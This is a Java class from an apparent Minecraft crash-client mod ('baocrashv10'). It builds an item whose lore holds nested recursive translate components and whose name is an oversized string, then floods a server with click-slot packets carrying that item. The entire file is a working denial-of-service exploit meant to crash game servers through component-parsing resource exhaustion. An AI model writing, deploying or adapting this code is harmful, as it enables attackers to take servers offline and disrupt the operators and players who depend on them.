package com.baosmp.baocrashv10.modules;
import it.unimi.dsi.fastutil.ints.Int2ObjectMaps;
import net.minecraft.item.ItemStack; import net.minecraft.item.Items;
import net.minecraft.nbt.NbtCompound; import net.minecraft.nbt.NbtList; import net.minecraft.nbt.NbtString;
import net.minecraft.network.packet.c2s.play.ClickSlotC2SPacket;
import net.minecraft.screen.slot.SlotActionType;
import net.minecraft.component.DataComponentTypes; import net.minecraft.component.type.NbtComponent;
import com.baosmp.baocrashv10.helpers.PacketHelper;
public class Vortex1 {
    public static void send(int packets, int power) {
        String t = "{\"translate\":\"%1$s\",\"with\":[{\"translate\":\"%1$s%1$s%1$s%1$s\",\"with\":[{\"translate\":\"%1$s%1$s%1$s%1$s\",\"with\":[{\"translate\":\"%1$s%1$s%1$s%1$s\",\"with\":[{\"translate\":\"%1$s%1$s%1$s%1$s\",\"with\":[\"..\"]}]}]}]}]}";
        NbtCompound display = new NbtCompound(); NbtList lore = new NbtList();
        String ex = "A".repeat(Math.min(power * 10, 32767));
        for (int i = 0; i < 4; ++i) lore.add(NbtString.of(t));
        display.put("Name", NbtString.of(ex)); display.put("Lore", lore);
        NbtCompound comp = new NbtCompound(); comp.put("display", display);
        ItemStack stack = new ItemStack(Items.CHERRY_CHEST_BOAT);
        stack.set(DataComponentTypes.CUSTOM_DATA, NbtComponent.of(comp));
        for (int i = 0; i < packets; i++) PacketHelper.send(new ClickSlotC2SPacket(0, 0, 1, 1, SlotActionType.PICKUP, stack, Int2ObjectMaps.emptyMap()));
    }
}